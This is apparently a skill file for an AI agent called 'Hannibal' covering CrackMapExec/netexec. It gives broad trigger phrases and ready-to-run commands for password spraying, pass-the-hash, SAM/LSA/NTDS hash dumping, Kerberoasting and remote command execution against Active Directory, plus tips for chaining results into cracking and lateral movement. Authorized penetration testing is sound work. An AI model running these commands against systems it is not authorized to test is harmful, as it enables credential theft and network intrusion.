---
name: crackmapexec
description: Use this skill whenever a task involves Active Directory or Windows network assessment, SMB enumeration, credential validation/spraying across hosts, pass-the-hash, dumping SAM/LSA/NTDS, listing shares, enumerating domain users/groups, checking for admin (local-admin) access, lateral movement via SMB/WinRM/MSSQL, "spray these creds", "who has admin on", "dump hashes from", "enumerate the domain", "check this password across the subnet", or any use of crackmapexec / CME / nxc / netexec. Trigger on phrases like "test these credentials on the network", "password spray AD", "pass the hash", "dump SAM", "list SMB shares", "find where I'm admin", or any mention of crackmapexec directly — even without the name when the task is AD/SMB post-exploitation or credential validation.
---

# CrackMapExec (CME)

## What It Is

CrackMapExec is a post-exploitation swiss-army knife for Windows/Active Directory networks. It validates credentials, enumerates and acts over SMB, LDAP, WinRM, MSSQL, SSH, RDP, and FTP across many hosts at once — covering credential spraying, share/user enumeration, hash dumping, and command execution.

**Check installed:** `crackmapexec --version` (or `crackmapexec smb --help`)
**No local root needed** to run, but raw `/etc/hosts`/Kerberos setup and binding low ports may want sudo. Privileged actions (`--sam`, `--ntds`, `-x`) require **valid admin credentials on the target**, not local root.

> **Succeeded by NetExec (`nxc`).** CrackMapExec is unmaintained; the active fork is **netexec** with the binary `nxc` and near-identical syntax (`nxc smb ...`). This doc uses `crackmapexec` syntax; swap the binary name for `nxc` where CME is not installed.

---

## How It Works

1. **Protocol + target** — you pick a protocol module (`smb`, `ldap`, `winrm`, `mssql`, `ssh`) and a target (IP, range, CIDR, or file).
2. **Authentication** — it attempts each user/password (or hash) combination against every target, in parallel.
3. **Access classification** — for each host it reports auth result and whether the credential grants **admin** (shown as `Pwn3d!`).
4. **Module actions** — flags/modules then enumerate (shares, users, sessions, password policy) or act (dump hashes, run commands).
5. **Logging** — results and looted data are cached under the CME workspace for later reuse.

**Default behavior** (`crackmapexec smb <target> -u <u> -p <p>`): authenticates and prints host OS/domain/signing info plus the credential result line — it stops on the first success per host unless `--continue-on-success` is set, and does not dump or execute anything without an explicit flag.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell — `crackmapexec <protocol> <target> -u <user> -p <pass> [flags]`. Non-interactive by default — agent-safe.
- **Privileges:** no local root required. Hash dumping and command exec need an account that is **local admin** on the target.
- **Read the result tags:** `[+]` = valid creds; `(Pwn3d!)` = admin/code-exec on that host; `[-]` = auth failed; `STATUS_LOGON_FAILURE`/`STATUS_ACCOUNT_LOCKED_OUT` tell you why.
- **Timeouts:** single host ~2–10s; a /24 spray ~1–10 min depending on `--continue-on-success`; `--ntds` on a busy DC can take minutes. Tune with `-t <threads>` (default ~100) and `--timeout`.
- **Exit codes:** generally `0` even when auth fails — **do not infer success from exit code; parse the `[+]`/`Pwn3d!` lines.**
- **Nothing-found vs failure:** all `[-]` lines = creds invalid (clean result, not an error). Connection refused / no route / `STATUS_*` storms = environment/target failure.
- **LOCKOUT RISK:** spraying valid usernames with multiple passwords trips AD account-lockout. Check the policy first (`--pass-pol`), use ONE password per round, and pace runs.
- **Cleanup:** command execution may drop service binaries (via `--exec-method smbexec/atexec/wmiexec`) and create temp files/services — CME cleans up, but verify. Looted hashes are cached under `~/.cme/` (or `~/.nxc/`).
- **Chain output to:** dumped hashes → hashcat/john (crack) or pass-the-hash with `-H`; enumerated users → kerbrute/impacket; `Pwn3d!` hosts → impacket `secretsdump`/`psexec`, evil-winrm.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Validate one credential on a host | `crackmapexec smb <ip> -u user -p pass` |
| Sweep a credential across a subnet | `crackmapexec smb 10.0.0.0/24 -u user -p pass` |
| Password spray (one pass, many users) | `crackmapexec smb <range> -u users.txt -p 'Winter2025!' --continue-on-success` |
| Pass-the-hash | `crackmapexec smb <ip> -u admin -H <NTLM_hash>` |
| Find where a cred is admin | sweep + look for `Pwn3d!` |
| Check password policy (before spraying) | `crackmapexec smb <ip> -u user -p pass --pass-pol` |
| List SMB shares | `--shares` |
| Enumerate logged-on users / sessions | `--loggedon-users` / `--sessions` |
| Dump local SAM hashes | `--sam` (needs admin) |
| Dump LSA secrets | `--lsa` (needs admin) |
| Dump NTDS.dit (Domain Controller) | `--ntds` (needs DA/admin on DC) |
| Enumerate domain users (LDAP) | `crackmapexec ldap <dc> -u user -p pass --users` |
| Run a command | `-x 'whoami'` or `-X '<powershell>'` |
| Null/anonymous session check | `-u '' -p ''` |
| Use Kerberos auth | `-k` / `--kerberos` |

---

## Protocol Modules

| Protocol | Use |
|----------|-----|
| `smb` | Core: auth, host info, shares, sessions, hash dumping, command exec, lateral movement. |
| `ldap` | Domain enumeration: users, groups, computers, BloodHound data, ASREProast/Kerberoast. |
| `winrm` | Validate WinRM creds and execute commands over WS-Management (5985/5986). |
| `mssql` | Auth to SQL Server, run queries, `xp_cmdshell` command exec. |
| `ssh` | Validate SSH credentials and run commands on *nix hosts. |
| `ftp` | Validate FTP credentials and list directories. |
| `rdp` | Validate RDP credentials / check NLA. |

---

## Authentication Options

| Flag | Description |
|------|-------------|
| `-u <user|file>` | Username or username list |
| `-p <pass|file>` | Password or password list |
| `-H <hash|file>` | NTLM hash for pass-the-hash (`LM:NT` or just NT) |
| `-d <domain>` | Domain name |
| `--local-auth` | Authenticate locally (SAM) instead of against the domain |
| `-k` / `--kerberos` | Use Kerberos authentication |
| `--aesKey <key>` | Kerberos AES key auth |
| `--continue-on-success` | Keep trying after the first valid credential (spraying) |
| `--no-bruteforce` | Pair user[i] with pass[i] (1:1) instead of full matrix |

---

## SMB Enumeration

| Flag | Description |
|------|-------------|
| `--shares` | List shares and the access (READ/WRITE) the credential has |
| `--sessions` | Active sessions on the host |
| `--loggedon-users` | Currently logged-on users |
| `--users` | Domain/local user accounts |
| `--groups` | Groups |
| `--computers` | Domain computer accounts |
| `--pass-pol` | Password policy (lockout threshold — check before spraying!) |
| `--disks` | Enumerate disks |
| `--rid-brute` | Enumerate users/groups by brute-forcing RIDs (works on null sessions) |

---

## Credential / Secret Dumping (admin required)

| Flag | Description |
|------|-------------|
| `--sam` | Dump local SAM account hashes |
| `--lsa` | Dump LSA secrets (cached creds, service account passwords) |
| `--ntds` | Dump the domain NTDS.dit (run against a DC with DA/admin) |
| `--ntds vss` | Use Volume Shadow Copy method for NTDS |
| `--dpapi` | Dump DPAPI-protected secrets |

---

## Command Execution

| Flag | Description |
|------|-------------|
| `-x <cmd>` | Run a CMD command on the target |
| `-X <cmd>` | Run a PowerShell command |
| `--exec-method <m>` | Execution backend: `smbexec`, `wmiexec`, `atexec`, `mmcexec` |
| `--put-file <src> <dst>` | Upload a file |
| `--get-file <src> <dst>` | Download a file |

---

## LDAP-Specific

| Flag | Description |
|------|-------------|
| `--users` | Enumerate domain users (with `--kdcHost` if needed) |
| `--groups` | Enumerate domain groups |
| `--asreproast <file>` | Collect AS-REP roastable hashes |
| `--kerberoasting <file>` | Collect Kerberoastable service hashes |
| `--trusted-for-delegation` | Find accounts trusted for delegation |
| `--bloodhound` | Collect BloodHound data (with `-c <collection>`) |

---

## Common Commands

```bash
# Validate a credential on one host
crackmapexec smb 192.168.1.10 -u admin -p password

# Sweep a credential across a subnet (look for Pwn3d!)
crackmapexec smb 192.168.1.0/24 -u admin -p password

# Check password policy BEFORE spraying (lockout threshold)
crackmapexec smb 192.168.1.10 -u guest -p '' --pass-pol

# Password spray: ONE password, many users, keep going
crackmapexec smb 192.168.1.0/24 -u users.txt -p 'Spring2025!' --continue-on-success

# Pass-the-hash
crackmapexec smb 192.168.1.10 -u admin -H aad3b435b51404eeaad3b435b51404ee:<NT>

# Local-auth pass-the-hash (local admin SAM)
crackmapexec smb 192.168.1.10 -u Administrator -H <NT> --local-auth

# Enumerate shares the credential can read/write
crackmapexec smb 192.168.1.10 -u admin -p password --shares

# Dump local SAM hashes (needs admin)
crackmapexec smb 192.168.1.10 -u admin -p password --sam

# Dump LSA secrets
crackmapexec smb 192.168.1.10 -u admin -p password --lsa

# Dump NTDS.dit from a Domain Controller (needs DA/admin)
crackmapexec smb 192.168.1.5 -u dauser -p password --ntds

# RID-brute users over a null session
crackmapexec smb 192.168.1.10 -u '' -p '' --rid-brute

# Enumerate domain users via LDAP
crackmapexec ldap 192.168.1.5 -u admin -p password --users

# Kerberoast via LDAP
crackmapexec ldap 192.168.1.5 -u admin -p password --kerberoasting roast.txt

# Run a command on the target
crackmapexec smb 192.168.1.10 -u admin -p password -x 'whoami /all'

# WinRM credential check + command
crackmapexec winrm 192.168.1.10 -u admin -p password -x 'hostname'

# MSSQL auth and command exec
crackmapexec mssql 192.168.1.20 -u sa -p password -x 'whoami'

# Modern fork (same syntax): nxc smb 192.168.1.0/24 -u admin -p password
```

---

## Caveats

- **Authorization is mandatory.** Credential spraying, hash dumping, and remote command execution against AD are high-impact intrusion actions — only run against networks you are explicitly authorized to test.
- **Account lockout is real.** Spraying valid usernames with several passwords locks accounts and alerts defenders. Run `--pass-pol` first, use one password per round, and stay under the threshold.
- **`Pwn3d!` = admin/code-exec** on that host; a plain `[+]` is valid creds without admin. Read the tags, not the exit code.
- **Dumping needs admin** on the target (`--sam`/`--lsa`) or DA/admin on the DC (`--ntds`). Without it those flags fail.
- **Command execution leaves artifacts** (services/temp files via the chosen `--exec-method`); CME cleans up but verify, and expect EDR/event-log detection.
- **CME is unmaintained** — prefer **netexec (`nxc`)** for current targets; some newer module flags exist only there. Confirm options with `crackmapexec <protocol> --help` (or `nxc <protocol> --help`).
- **Looted data is cached** under `~/.cme/` (or `~/.nxc/`) — treat it as sensitive and clean up after the engagement.
